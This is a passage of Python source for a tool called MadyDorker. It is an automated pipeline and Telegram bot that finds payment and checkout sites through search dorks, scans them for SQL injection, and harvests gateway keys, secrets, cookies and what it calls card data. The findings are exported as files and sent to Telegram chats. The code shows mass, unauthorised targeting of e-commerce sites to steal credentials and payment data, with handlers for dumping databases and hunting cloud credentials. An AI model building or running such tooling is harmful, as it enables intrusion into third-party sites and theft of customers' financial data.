            cycle = 0
            while self.running:
                cycle += 1

                if self.config.max_cycles > 0 and cycle > self.config.max_cycles:
                    logger.info(f"Max cycles ({self.config.max_cycles}) reached")
                    break

                # v3.3: Inject unscanned payment sites at top of each cycle
                if self.payment_discoverer:
                    try:
                        unscanned = self.db.get_unscanned_payment_sites(
                            max_age_hours=getattr(self.config, 'pay_rescan_hours', 48),
                            limit=50,
                        )
                        if unscanned:
                            pay_urls = [s['url'] for s in unscanned]
                            logger.info(f"🎯 Injecting {len(pay_urls)} payment sites for priority scan")
                            batch_results = []
                            batch_findings = []
                            tasks = []
                            for url in pay_urls:
                                if not self.running:
                                    break
                                tasks.append(
                                    self._process_url_safe(url, batch_results, batch_findings)
                                )
                            if tasks:
                                await asyncio.gather(*tasks, return_exceptions=True)
                                # Mark as scanned
                                for s in unscanned[:len(tasks)]:
                                    found_sqli = any(s['domain'] in str(f) for f in batch_findings)
                                    self.db.mark_payment_site_scanned(s['domain'], sqli_found=found_sqli)
                                if batch_findings:
                                    await self._send_progress(
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🎯💰 <b>Payment Site Scan</b>\n\n"
                                        f"<b>Scanned:</b>  {len(pay_urls)} payment sites\n"
                                        f"<b>Vulns found:</b> {len(batch_findings)}\n"
                                        f"━━━━━━━━━━━━━━━━━━━━"
                                    )
                    except Exception as e:
                        logger.debug(f"Payment site injection error: {e}")

                await self.run_dork_cycle()

                if self.running and self.config.continuous:
                    logger.info(
                        f"Cycle complete, waiting {self.config.cycle_delay}s before next..."
                    )
                    await asyncio.sleep(self.config.cycle_delay)
                else:
                    break

        except asyncio.CancelledError:
            logger.info("Pipeline cancelled")
        except Exception as e:
            logger.error(f"Pipeline error: {e}")
            try:
                await self.reporter.report_error(str(e), "main pipeline")
            except Exception:
                pass
        finally:
            # v7.9: Clean up any orphaned consumer workers from a crashed cycle
            if getattr(self, '_active_consumer_tasks', None):
                logger.info("[ProdCon] Cleaning up orphaned consumer workers...")
                _q = self._active_url_queue
                for _ in range(getattr(self, '_active_num_consumers', 0)):
                    try:
                        await _q.put(self._URL_QUEUE_SENTINEL)
                    except Exception:
                        pass
                await asyncio.gather(*self._active_consumer_tasks, return_exceptions=True)
                self._active_consumer_tasks = None
                self._active_url_queue = None
                logger.info("[ProdCon] Orphaned consumer workers cleaned up")
            # Cancel background tasks (guard against None if startup failed)
            for _t in [status_task, export_task, pay_discover_task]:
                if _t is not None:
                    _t.cancel()
            # Wait for cancelled tasks to finish before closing DB
            _all_tasks = [t for t in [status_task, export_task, pay_discover_task] if t is not None]
            for _t in _all_tasks:
                try:
                    await _t
                except (asyncio.CancelledError, Exception):
                    pass
            # Write final export on shutdown (guarded so db.close always runs)
            try:
                await self._write_export()
            except Exception as e:
                logger.debug(f"Final export error: {e}")
            try:
                self._save_state()
            except Exception as e:
                logger.debug(f"Save state error: {e}")
            # v7.0 F.3: Generate HTML report (v9.6: with LLM narrative)
            try:
                _ts = datetime.now().strftime('%Y%m%d_%H%M%S')
                _html_path = await self.reporter.generate_html_report_async(
                    f"exports/report_{_ts}.html"
                )
                logger.info(f"HTML scan report written: {_html_path}")
            except Exception as e:
                logger.debug(f"HTML report generation error: {e}")
            # F3: Close shared HTTP session in browser engine
            if hasattr(self, "browser_engine") and self.browser_engine:
                try:
                    await self.browser_engine.cleanup()
                except Exception as e:
                    logger.debug(f"Browser engine cleanup error: {e}")
            # F4: Close notifier + key_validator sessions
            if hasattr(self, "notifier") and self.notifier:
                try:
                    await self.notifier.close()
                except Exception as e:
                    logger.debug(f"Notifier close error: {e}")
            # v7.0 F.4: Close webhook notifier session
            if hasattr(self.reporter, "_webhooks"):
                try:
                    await self.reporter._webhooks.close()
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    pass
            if hasattr(self, "key_validator") and self.key_validator:
                try:
                    await self.key_validator.close()
                except Exception as e:
                    logger.debug(f"KeyValidator close error: {e}")
            if hasattr(self, "db"):
                self.db.close()
            self.running = False
            logger.info("Pipeline stopped")

    async def stop(self):
        """Stop the pipeline."""
        self.running = False
        self._save_state()
        # Stop proxy manager background tasks
        if self.proxy_manager:
            await self.proxy_manager.stop()
        # Close notifier session (H6)
        if self.notifier:
            try:
                await self.notifier.close()
            except Exception as e:
                logger.debug(f"Notifier close error: {e}")
        # Close key_validator session (H3)
        if self.key_validator:
            try:
                await self.key_validator.close()
            except Exception as e:
                logger.debug(f"KeyValidator close error: {e}")
        # Close shared HTTP session
        if self._shared_session and not self._shared_session.closed:
            try:
                await self._shared_session.close()
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass
        logger.info("Pipeline stop requested")

    async def _status_loop(self):
        """Periodically send status updates (every 15min, only if stats changed)."""
        _last_status_hash = ""
        _maintenance_counter = 0
        while self.running:
            try:
                await asyncio.sleep(900)  # Every 15 minutes
                if self.running:
                    # F7: Run DB maintenance every hour (4 x 15min)
                    _maintenance_counter += 1
                    if _maintenance_counter >= 4:
                        _maintenance_counter = 0
                        try:
                            self.db.maintenance()
                        except Exception as e:
                            logger.debug(f"DB maintenance error: {e}")

                    stats = self.get_stats()
                    # Only send if something actually changed
                    status_hash = f"{stats['urls_scanned']}_{stats['gateways_found']}_{stats['sqli_vulns']}_{stats['secrets_found']}_{stats['cards_found']}"
                    if status_hash == _last_status_hash:
                        continue
                    _last_status_hash = status_hash
                    await self._send_progress(
                        f"📊 <b>Status Update</b>\n"
                        f"⏱ Uptime: {stats.get('uptime', 'N/A')}\n"
                        f"🔄 Cycles: {stats['cycles']} | URLs: {stats['urls_scanned']}\n"
                        f"🔑 Gateways: {stats['gateways_found']} | 💳 Cards: {stats['cards_found']}\n"
                        f"🔓 SQLi: {stats['sqli_vulns']} | 🔐 Secrets: {stats['secrets_found']}"
                    )
                    await self.reporter.report_status(
                        {
                            "Cycle": self.cycle_count,
                            "Seen Domains": len(self.seen_domains),
                            "Found Gateways": len(self.found_gateways),
                            "Found Cards": len(self.found_cards),
                        }
                    )
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"Status loop error: {e}")

    async def _send_export_file(self, filepath: str):
        """Send an export file to the chat via Telegram."""
        if not self._chat_id:
            return
        stats = self.get_stats()
        caption = (
            f"📁 Auto-Export (every {self._auto_export_threshold} hits)\n"
            f"URLs: {stats['urls_scanned']} | "
            f"SQLi: {stats['sqli_vulns']} | "
            f"Secrets: {stats['secrets_found']} | "
            f"Gateways: {stats['gateways_found']} | "
            f"Cards: {stats['cards_found']}"
        )
        try:
            from telegram import Bot

            bot = Bot(token=self.reporter.bot_token)
            with open(filepath, "rb") as f:
                await bot.send_document(
                    chat_id=self._chat_id,
                    document=f,
                    filename=os.path.basename(filepath),
                    caption=caption,
                )
            logger.info(f"Auto-export sent: {os.path.basename(filepath)}")
        except Exception as e:
            logger.debug(f"Auto-export send failed: {e}")
            await self._send_progress(
                f"📁 <b>Auto-Export Saved</b>\n"
                f"<code>{os.path.basename(filepath)}</code>\n"
                f"{caption}"
            )

    async def _export_loop(self):
        """Export a .txt report every hour with all findings."""
        while self.running:
            try:
                await asyncio.sleep(3600)  # Every 1 hour
                if self.running:
                    filepath = await self._write_export()
                    if filepath:
                        # Text summary
                        await self._send_progress(
                            f"📁 <b>Hourly Export Saved</b>\n"
                            f"<code>{os.path.basename(filepath)}</code>\n"
                            f"SQLi: {len(self.vulnerable_urls)} | "
                            f"Secrets: {len(self.found_secrets)} | "
                            f"Gateways: {len(self.found_gateways)} | "
                            f"Cards: {len(self.found_cards)}"
                        )
                        # Send .txt file as document attachment
                        await self._send_export_file(filepath)
                        # Also send to report group
                        if self._report_chat_id:
                            await self._send_to_report_group(
                                f"📁 <b>Hourly Export #{self._export_counter}</b>\n"
                                f"⏱ Uptime: {self.get_stats().get('uptime', 'N/A')}\n"
                                f"URLs scanned: {self.urls_scanned}\n"
                                f"🔓 SQLi: {len(self.vulnerable_urls)}\n"
                                f"🔐 Secrets: {len(self.found_secrets)}\n"
                                f"🔑 Gateways: {len(self.found_gateways)}\n"
                                f"💳 Cards: {len(self.found_cards)}\n"
                                f"File: <code>{os.path.basename(filepath)}</code>"
                            )
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"Export loop error: {e}")

    async def _payment_discovery_loop(self):
        """Autonomous payment site discovery v2 — adaptive interval, all 10 phases."""
        _base_interval = getattr(self.config, 'pay_discovery_interval', 7200)
        _initial_delay = 300  # 5 min delay to let pipeline warm up first

        await asyncio.sleep(_initial_delay)

        while self.running:
            try:
                logger.info("[PayDiscover] 🎯 Starting autonomous discovery cycle v2...")

                async def _progress(msg):
                    await self._send_progress(msg)

                # All 10 phases: dorks, ct, tech, verify, backlinks, directories,
                #                 wayback, sitemaps, deep_checkout, form_analysis
                all_methods = [
                    "dorks", "ct", "tech", "verify",
                    "backlinks", "directories",
                    "wayback", "sitemaps", "deep_checkout", "form_analysis",
                ]

                results = await self.payment_discoverer.run_full_discovery(
                    methods=all_methods,
                    report_callback=_progress,
                )

                if results:
                    # Persist all discoveries to DB
                    known = set(self.db.get_payment_site_domains())
                    new_count = 0
                    for site in results:
                        try:
                            if site.domain not in known:
                                new_count += 1
                                known.add(site.domain)
                            self.db.save_payment_site(
                                domain=site.domain,
                                url=site.url,
                                gateway=site.gateway,
                                method=site.method,
                                confidence=site.confidence,
                                has_params=site.has_params,
                                html_matches=site.html_matches,
                            )
                        except Exception as e:
                            logger.debug(f"[PayDiscover] DB save error: {e}")

                    # Refresh priority domain cache
                    self._payment_domains = self.db.get_payment_site_domains()

                    # Inject high-value checkout URLs into scanner queue
                    high_value = self.payment_discoverer.get_high_value_sites(min_value=0.5)
                    if high_value:
                        injected = 0
                        for site in high_value[:50]:
                            for url in (site.checkout_urls + site.form_actions):
                                if '?' in url or '=' in url:
                                    try:
                                        self._priority_queue.put_nowait({
                                            'url': url,
                                            'source': 'payment_checkout',
                                            'priority': int(site.value_score * 100),
                                        })
                                        injected += 1
                                    except Exception as e:
                                        logger.debug(f"injecting site into queue: {e}")
                        if injected:
                            logger.info(f"[PayDiscover] Injected {injected} checkout URLs into scanner queue")

                    # Calculate adaptive interval for next run
                    _interval = self.payment_discoverer.get_adaptive_interval(_base_interval)

                    total = self.db.payment_site_count()
                    sites_with_forms = sum(1 for s in results if s.form_actions)
                    avg_value = sum(s.value_score for s in results) / max(len(results), 1)
                    yield_rate = self.payment_discoverer.dork_scorer.get_yield_rate()

                    await self._send_progress(
                        f"🎯 <b>Auto-Discovery v2 Complete</b>\n\n"
                        f"💳 New sites: <b>{new_count}</b>\n"
                        f"📦 Total DB: <b>{total}</b>\n"
                        f"📝 With forms: <b>{sites_with_forms}</b>\n"
                        f"💎 Avg value: <b>{avg_value:.0%}</b>\n"
                        f"📈 Yield rate: <b>{yield_rate:.1%}</b>\n"
                        f"⏰ Next in {_interval // 3600}h {(_interval % 3600) // 60}m"
                    )
                else:
                    _interval = self.payment_discoverer.get_adaptive_interval(_base_interval)

                logger.info(f"[PayDiscover] Cycle done. Next in {_interval}s. "
                           f"Total payment sites: {self.db.payment_site_count()}")

            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"[PayDiscover] Loop error: {e}", exc_info=True)
                _interval = _base_interval

            # Adaptive wait for next discovery cycle
            await asyncio.sleep(_interval)

    async def _write_export(self) -> Optional[str]:
        """Write comprehensive exports in .txt, .json, and .csv formats."""
        self._export_counter += 1
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        base_path = os.path.join(self._export_dir, f"dorker_export_{ts}")

        stats = self.get_stats()

        # ════════════ TXT EXPORT ════════════
        lines = []
        lines.append("=" * 70)
        lines.append(f"  MadyDorker v{VERSION} — Export #{self._export_counter}")
        lines.append(f"  Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        lines.append(f"  Uptime: {stats.get('uptime', 'N/A')}")
        lines.append("=" * 70)
        lines.append("")

        # — Summary —
        lines.append("--- SUMMARY ---")
        lines.append(f"Cycles completed: {self.cycle_count}")
        lines.append(f"URLs scanned: {self.urls_scanned}")
        lines.append(f"Domains seen: {len(self.seen_domains)}")
        lines.append(f"SQLi vulns: {len(self.vulnerable_urls)}")
        lines.append(f"Secrets found: {len(self.found_secrets)}")
        lines.append(f"Gateways found: {len(self.found_gateways)}")
        lines.append(f"Cards found: {len(self.found_cards)}")
        lines.append(
            f"Cookies: {stats.get('cookies_total', 0)} (B3: {stats.get('b3_cookies', 0)})"
        )
        lines.append("")

        # — Vulnerable URLs (SQLi) —
        if self.vulnerable_urls:
            lines.append("--- VULNERABLE URLs (SQLi) ---")
            for v in self.vulnerable_urls:
                url = v.get("url", "N/A")
                param = v.get("param", v.get("parameter", "?"))
                technique = v.get("technique", v.get("type", "?"))
                dbms = v.get("dbms", "?")
                lines.append(f"  [{technique}/{dbms}] param={param}")
                lines.append(f"    {url}")
            lines.append("")

        # — Secrets —
        if self.found_secrets:
            lines.append("--- SECRETS ---")
            for s in self.found_secrets:
                stype = s.get("type", "unknown")
                value = s.get("value", "")
                source = s.get("url", s.get("source", "N/A"))
                lines.append(f"  [{stype}] {value}")
                lines.append(f"    Source: {source}")
            lines.append("")

        # — Gateways —
        if self.found_gateways:
            lines.append("--- GATEWAYS ---")
            for g in self.found_gateways:
                url = g.get("url", "N/A")
                gtype = g.get("type", g.get("gateway", "?"))
                lines.append(f"  [{gtype}] {url}")
            lines.append("")

        # — Cards —
        if self.found_cards:
            lines.append("--- CARDS ---")
            for c in self.found_cards:
                card = c if isinstance(c, str) else c.get("card", str(c))
                lines.append(f"  {card}")
            lines.append("")

        # — B3 Cookies —
        try:
            b3_cookies = self.db.get_b3_cookies()
            if b3_cookies:
                lines.append("--- B3 COOKIES ---")
                for bc in b3_cookies:
                    lines.append(f"  {bc.get('name', '?')}={bc.get('value', '?')}")
                    lines.append(f"    Domain: {bc.get('domain', '?')}")
                lines.append("")
        except Exception as e:
            logger.debug(f"building cookie report: {e}")

        # — ALL Cookies (grouped by domain) —
        try:
            all_cookies = self.db.get_all_cookies()
            if all_cookies:
                lines.append("--- ALL COOKIES ---")
                by_domain = {}
                for c in all_cookies:
                    dom = c.get("domain", "?")
                    if dom not in by_domain:
                        by_domain[dom] = []
                    by_domain[dom].append(c)
                for dom in sorted(by_domain.keys()):
                    lines.append(f"  [{dom}]")
                    for c in by_domain[dom]:
                        ctype = c.get("cookie_type", "")
                        tag = f" ({ctype})" if ctype else ""
                        lines.append(
                            f"    {c.get('cookie_name', '?')}={c.get('cookie_value', '?')}{tag}"
                        )
                    lines.append("")
                lines.append("")
        except Exception as e:
            logger.debug(f"building secrets report: {e}")

        # — All Scanned Domains —
        if self.seen_domains:
            lines.append("--- SCANNED DOMAINS ---")
            for d in sorted(self.seen_domains):
                lines.append(f"  {d}")
            lines.append("")

        # — Port Scan Results —
        try:
            port_scans = self.db.get_port_scans(limit=500)
            if port_scans:
                lines.append("--- PORT SCANS ---")
                by_domain = {}
                for ps in port_scans:
                    dom = ps.get("domain", "?")
                    if dom not in by_domain:
                        by_domain[dom] = []
                    by_domain[dom].append(ps)
                for dom, ports in sorted(by_domain.items()):
                    open_ports = [
                        f"{p.get('port', '?')}/{p.get('service', '?')}" for p in ports
                    ]
                    lines.append(f"  {dom}: {', '.join(open_ports)}")
                lines.append("")
        except Exception as e:
            logger.debug(f"building port scan report: {e}")

        lines.append("=" * 70)
        lines.append(f"  End of export — {len(lines)} lines")
        lines.append("=" * 70)

        txt_path = f"{base_path}.txt"
        json_path = f"{base_path}.json"
        csv_path = f"{base_path}.csv"
        exported_files = []

        try:
            # Write TXT
            with open(txt_path, "w") as f:
                f.write("\n".join(lines))
            exported_files.append(txt_path)

            # Write JSON — structured export of all findings
            import json as _json

            json_data = {
                "export_id": self._export_counter,
                "generated": datetime.now().isoformat(),
                "uptime": stats.get("uptime", ""),
                "summary": {
                    "cycles": self.cycle_count,
                    "urls_scanned": self.urls_scanned,
                    "domains_seen": len(self.seen_domains),
                    "sqli_vulns": len(self.vulnerable_urls),
                    "secrets_found": len(self.found_secrets),
                    "gateways_found": len(self.found_gateways),
                    "cards_found": len(self.found_cards),
                },
                "vulnerable_urls": self.vulnerable_urls[-500:],
                "gateways": self.found_gateways[-500:],
                "secrets": self.found_secrets[-500:],
                "cards": self.found_cards[-200:],
                "cookies": self.db.get_all_cookies() if hasattr(self, "db") else [],
                "b3_cookies": self.db.get_b3_cookies() if hasattr(self, "db") else [],
            }
            with open(json_path, "w") as f:
                _json.dump(json_data, f, indent=2, default=str)
            exported_files.append(json_path)

            # Write CSV — vulnerable URLs for easy import/sorting
            import csv as _csv

            with open(csv_path, "w", newline="") as f:
                writer = _csv.writer(f)
                writer.writerow(["type", "url", "detail", "dbms", "technique", "time"])
                for v in self.vulnerable_urls:
                    writer.writerow(
                        [
                            "sqli",
                            v.get("url", ""),
                            v.get("param", v.get("parameter", "")),
                            v.get("dbms", ""),
                            v.get("technique", v.get("type", "")),
                            v.get("time", v.get("found_at", "")),
                        ]
                    )
                for g in self.found_gateways:
                    writer.writerow(
                        [
                            "gateway",
                            g.get("url", ""),
                            g.get("type", ""),
                            "",
                            "",
                            g.get("time", ""),
                        ]
                    )
                for s in self.found_secrets:
                    writer.writerow(
                        [
                            "secret",
                            s.get("url", ""),
                            s.get("type", ""),
                            "",
                            s.get("value", ""),
                            s.get("time", ""),
                        ]
                    )
            exported_files.append(csv_path)

            logger.info(
                f"Export #{self._export_counter}: {len(exported_files)} files written ({len(lines)} txt lines)"
            )
            self._last_export_time = datetime.now()
            return txt_path  # Return primary txt path for Telegram upload
        except Exception as e:
            logger.error(f"Export write failed: {e}")
            return None

    def get_stats(self) -> Dict:
        """Get current statistics including DB stats."""
        uptime = ""
        if self.start_time:
            delta = datetime.now() - self.start_time
            hours = int(delta.total_seconds() // 3600)
            minutes = int((delta.total_seconds() % 3600) // 60)
            uptime = f"{hours}h {minutes}m"

        # Get DB stats
        db_stats = {}
        if hasattr(self, "db"):
            try:
                db_stats = self.db.get_stats()
            except Exception as e:
                logger.debug(f"getting DB stats: {e}")

        # Use DB counts (persisted) with in-memory as fallback
        gw_count = (
            self.db.get_gateway_count()
            if hasattr(self, "db")
            else len(self.found_gateways)
        )
        sec_count = (
            self.db.get_secret_count()
            if hasattr(self, "db")
            else len(self.found_secrets)
        )
        vuln_count = (
            self.db.get_vuln_count()
            if hasattr(self, "db")
            else len(self.vulnerable_urls)
        )
        card_count = (
            self.db.get_card_count() if hasattr(self, "db") else len(self.found_cards)
        )
        scan_count = db_stats.get("scans", self.urls_scanned)
        domain_count = db_stats.get("domains", len(self.seen_domains))

        return {
            "running": self.running,
            "uptime": uptime,
            "cycles": self.cycle_count,
            "urls_scanned": max(self.urls_scanned, scan_count),
            "seen_domains": max(len(self.seen_domains), domain_count),
            "gateways_found": gw_count,
            "secrets_found": sec_count,
            "sqli_vulns": vuln_count,
            "cards_found": card_count,
            "cookies_total": db_stats.get("cookies", 0),
            "b3_cookies": db_stats.get("b3_cookies", 0),
            "blocked_domains": len(self.db.get_blocked_domains())
            if hasattr(self, "db")
            else 0,
            "content_hashes": db_stats.get("content_hashes", 0),
            **self.reporter.get_stats(),
        }


# ==================== TELEGRAM BOT HANDLERS ====================
# CRITICAL FIX #7: Import command handlers and auth from pipeline.reporting

from pipeline.reporting import (
    # Auth/permission checks
    _get_owner_id, _is_owner, _is_authorized, _deny_access, require_auth, require_owner,
    # Rate limiting
    check_rate_limit,
    # SSRF protection
    _is_internal_url,
    # UI builders
    _build_main_menu, _build_stats_header, menu_callback,
    # Command handlers (Phase 1)
    cmd_start, cmd_dorkon, cmd_dorkoff, cmd_status, cmd_scan, cmd_deepscan, cmd_recon,
    cmd_credcheck, cmd_inject, cmd_authscan, cmd_mass, cmd_stopscan,
    cmd_cookies, cmd_cookiehunt, cmd_dorkstats, cmd_sqlistats, cmd_secrets, cmd_dumps,
    cmd_categories, cmd_target, cmd_firecrawl, cmd_captcha, cmd_proxy, cmd_browser,
    cmd_ecom, cmd_crawlstats, cmd_ports, cmd_oob, cmd_unionstats, cmd_keys,
    cmd_hotreload, cmd_skip, cmd_unblock, cmd_stores, cmd_del, cmd_skvalidate, cmd_checkkey,
    cmd_dorkmode, cmd_topdorks, cmd_paydiscover, cmd_paystop, cmd_paystats,
    cmd_register, cmd_activate, cmd_deactivate, cmd_users, cmd_myid,
    cmd_ratelimit, cmd_apifuzz, cmd_report, cmd_schedule, cmd_panel, cmd_export,
    cmd_setgroup,
    # Command handlers (Phase 2: Advanced Scanners)
    cmd_xss, cmd_ssti, cmd_lfi, cmd_nosql, cmd_graphql, cmd_subs, cmd_fuzz,
    # Command handlers (Phase 3: Additional Scanners)
    cmd_cors, cmd_crlf, cmd_jwt, cmd_redirect, cmd_ssrf, cmd_websocket,
    # Command handlers (Phase 4: Advanced Tools & AI)
    cmd_nuclei, cmd_dorkgen,
    # Command handlers (Phase 5: Intelligence & Reporting)
    cmd_exportjson, cmd_webhooks, cmd_chains,
    # Command handlers (Phase 6: ML & Advanced Features)
    cmd_mlfilter, cmd_pluginmgr, cmd_businesslogic,
    # Command handlers (Phase 7a: Data-Aware ML)
    cmd_mlmodel, cmd_datafilter, cmd_datahunt,
    # Command handlers (Phase 7b: Payment API Security)
    cmd_cardpayload, cmd_apipayment, cmd_paymentfuzzer, cmd_gatewaytest, cmd_webhook_enum, cmd_idor_payment,
    # Command handlers (Phase 7c: Database & Cloud Discovery)
    cmd_dbhunter, cmd_cloudcreds, cmd_s3enum, cmd_dbdump, cmd_metadata_enum, cmd_snowflake_enum, cmd_azure_storage_enum,
    reg_callback,
    # Phase 8b: Mass bulk checker
    cmd_masschk, _handle_feed_upload,
    # Global state
    scan_tasks,
    _user_cmd_timestamps, _RATE_LIMIT_SECONDS,
)

pipeline: Optional[MadyDorkerPipeline] = None
pipeline_task: Optional[asyncio.Task] = None


def get_pipeline(config: DorkerConfig = None) -> MadyDorkerPipeline:
    """Get or create the pipeline instance."""
    global pipeline
    if pipeline is None:
        pipeline = MadyDorkerPipeline(config)
    return pipeline


# ═══════════════════════════ USER AUTH SYSTEM ═══════════════════════════


# All command handlers and menu_callback moved to pipeline.reporting (CRITICAL FIX #7)

# menu_callback is now imported from pipeline.reporting (CRITICAL FIX #7)

# ================== REGISTRATION & AUTH COMMANDS ==================
# All moved to pipeline.reporting (CRITICAL FIX #7)
# Imports at the top handle these functions via:
# from pipeline.reporting import (cmd_register, cmd_activate, cmd_deactivate, 
#                                  cmd_users, cmd_myid, reg_callback, ...)






  # ==================== ENTRY POINT ==


async def cmd_dorkoff(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /dorkoff command — stop dorking pipeline."""
    if not await require_owner(update): return
    global pipeline_task
    p = get_pipeline()
    if not p.running:
        await update.message.reply_text("Pipeline is not running.")
        return

    await p.stop()

    # Cancel the task if it's still running
    if pipeline_task and not pipeline_task.done():
        pipeline_task.cancel()
        try:
            await pipeline_task
        except asyncio.CancelledError:
            pass
    pipeline_task = None

    stats = p.get_stats()
    await update.message.reply_text(
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "  🛑 <b>Pipeline Stopped</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"\n"
        f"  ⏱ Uptime: {stats.get('uptime', 'N/A')}\n"
        f"  🔄 Cycles: {stats['cycles']}\n"
        f"  🌐 URLs: {stats['urls_scanned']}\n"
        f"  🎯 Vulns: {stats['sqli_vulns']}\n"
        f"  🔑 Keys: {stats['gateways_found']}\n"
        f"\n"
        f"  Use /dorkon to restart\n",
        parse_mode="HTML",
    )


async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /status command — live dashboard."""
    if not await require_owner(update): return
    p = get_pipeline()
    stats = p.get_stats()

    status_icon = "🟢" if stats["running"] else "⚫"
    status_text = "ACTIVE" if stats["running"] else "IDLE"

    # Build a progress bar for cycle progress
    dorks_proc = stats.get("dorks_processed", 0)

    text = (
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"  {status_icon} <b>MadyDorker — {status_text}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"\n"
        f"  ⏱ Uptime: <b>{stats.get('uptime', '—')}</b>\n"
        f"  🔄 Cycles: <b>{stats['cycles']}</b>\n"
        f"  📋 Dorks run: <b>{dorks_proc:,}</b>\n"
        f"\n"
        "┌─── <b>SCANNING</b> ────────────┐\n"
        f"│  🌐 URLs scanned: <b>{stats['urls_scanned']:,}</b>\n"
        f"│  🏷 Domains seen: <b>{stats['seen_domains']:,}</b>\n"
        "│\n"
        "├─── <b>FINDINGS</b> ────────────┤\n"
        f"│  🔓 SQLi vulns: <b>{stats['sqli_vulns']}</b>\n"
        f"│  🔑 Gateway keys: <b>{stats['gateways_found']}</b>\n"
        f"│  🔐 Secrets: <b>{stats['secrets_found']}</b>\n"
        f"│  💳 Card data: <b>{stats['cards_found']}</b>\n"
        f"│  🔌 Open ports: <b>{stats.get('ports_found', 0)}</b> ({stats.get('port_services', 0)} services)\n"
        "│\n"
        "├─── <b>COOKIES</b> ─────────────┤\n"
        f"│  🍪 Total: <b>{stats.get('cookies_total', 0)}</b>\n"
        f"│  🔵 B3 traces: <b>{stats.get('b3_cookies', 0)}</b>\n"
        "│\n"
        "├─── <b>SYSTEM</b> ──────────────┤\n"
        f"│  📨 Messages: {stats.get('messages_sent', 0)}\n"
        f"│  ❌ Errors: {stats.get('errors', 0)}\n"
        f"│  🚫 Blocked: {stats.get('blocked_domains', 0)} domains\n"
        "└──────────────────────────┘\n"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_cookies(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /cookies command — show ALL extracted cookies."""
    if not await require_owner(update): return
    p = get_pipeline()

    text = "🍪 <b>Extracted Cookies</b>\n\n"

    if hasattr(p, "db"):
        # B3 cookies (top priority section)
        b3_cookies = p.db.get_b3_cookies()
        if b3_cookies:
            text += f"🔵 <b>B3 Distributed Tracing ({len(b3_cookies)}):</b>\n"
            for entry in b3_cookies[:20]:
                text += f"  <b>{entry.get('name', '?')}</b>: <code>{entry.get('value', '?')}</code>\n"
                text += f"  📍 {entry.get('url', '?')[:50]}\n\n"
        else:
            text += "🔵 B3 Cookies: None found yet\n\n"

        # ALL cookies grouped by domain
        all_cookies = p.db.get_all_cookies()
        if all_cookies:
            # Group by domain
            by_domain = {}
            for entry in all_cookies:
                url = entry.get("url", "?")
                try:
                    domain = urlparse(url).netloc or url[:40]
                except Exception:
                    domain = url[:40]
                by_domain.setdefault(domain, []).append(entry)

            text += f"🌐 <b>All Cookies by Domain ({len(all_cookies)} total, {len(by_domain)} domains):</b>\n\n"

            for domain, cookies in sorted(by_domain.items())[:30]:
                text += f"<b>📍 {domain}</b>\n"
                for c in cookies[:10]:
                    name = c.get("name", "?")
                    value = c.get("value", "?")
                    ctype = c.get("type", "")
                    tag = ""
                    if ctype == "session":
                        tag = " 🔐"
                    elif ctype == "auth":
                        tag = " 🔑"
                    elif ctype == "b3":
                        tag = " 🔵"
                    text += f"  <code>{name}={value}</code>{tag}\n"
                if len(cookies) > 10:
                    text += f"  ... +{len(cookies) - 10} more\n"
                text += "\n"
        else:
            text += "🌐 No cookies collected yet.\n\n"

        # Stats
        session_cookies = p.db.get_session_cookies()
        text += f"📊 <b>Summary:</b> {len(all_cookies)} total | {len(session_cookies)} session/auth | {len(b3_cookies)} b3\n"
    else:
        text += "Database not initialized.\n"

    # Also show in-memory scanner cookies
    if hasattr(p, "sqli_scanner"):
        b3_mem = p.sqli_scanner.get_b3_cookies()
        if b3_mem:
            text += f"\n🔵 <b>B3 from Current Session ({len(b3_mem)}):</b>\n"
            for url, cookies in list(b3_mem.items())[:10]:
                text += f"  📍 {url[:50]}\n"
                for name, value in cookies.items():
                    text += f"    {name}: <code>{value}</code>\n"

    # Cookie Hunter stats
    if hasattr(p, "cookie_hunter") and p.cookie_hunter:
        text += f"\n{p.cookie_hunter.get_stats_text()}\n"

    # E-commerce checker stats
    if hasattr(p, "ecom_checker") and p.ecom_checker:
        text += f"\n{p.ecom_checker.get_stats_text()}\n"

    if len(text) > 4000:
        parts = [text[i : i + 4000] for i in range(0, len(text), 4000)]
        for part in parts:
            await update.message.reply_text(part, parse_mode="HTML")
    else:
        await update.message.reply_text(text, parse_mode="HTML")


async def cmd_cookiehunt(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /cookiehunt <url> command — actively hunt a URL for B3 + gateway cookies."""
    if not await require_owner(update): return
    p = get_pipeline()

    if not p.cookie_hunter:
        await update.message.reply_text(
            "❌ Cookie Hunter is not enabled. Set cookie_hunter_enabled=True in config."
        )
        return

    args = context.args
    if not args:
        await update.message.reply_text(
            "🍪 <b>Cookie Hunter</b>\n\n"
            "Usage: <code>/cookiehunt &lt;url&gt;</code>\n\n"
            "Actively probes the URL for:\n"
            "  🔵 B3 distributed tracing cookies/headers\n"
            "  🏦 Payment gateway cookies (Stripe, Braintree, PayPal, etc.)\n"
            "  🛒 Commerce/checkout cookies\n"
            "  🔍 Gateway SDK detection in HTML\n"
            "  📡 Checkout page probing\n\n"
            "Or use <code>/cookiehunt stats</code> for hunt statistics.",
            parse_mode="HTML",
        )
        return

    if args[0].lower() == "stats":
        text = p.cookie_hunter.get_stats_text()
        await update.message.reply_text(text, parse_mode="HTML")
        return

    url = args[0]
    if not url.startswith("http"):
        url = f"https://{url}"

    await update.message.reply_text(
        f"🍪 Hunting cookies at <code>{url[:80]}</code>...", parse_mode="HTML"
    )

    try:
        result = await p.cookie_hunter.hunt_and_report(url)

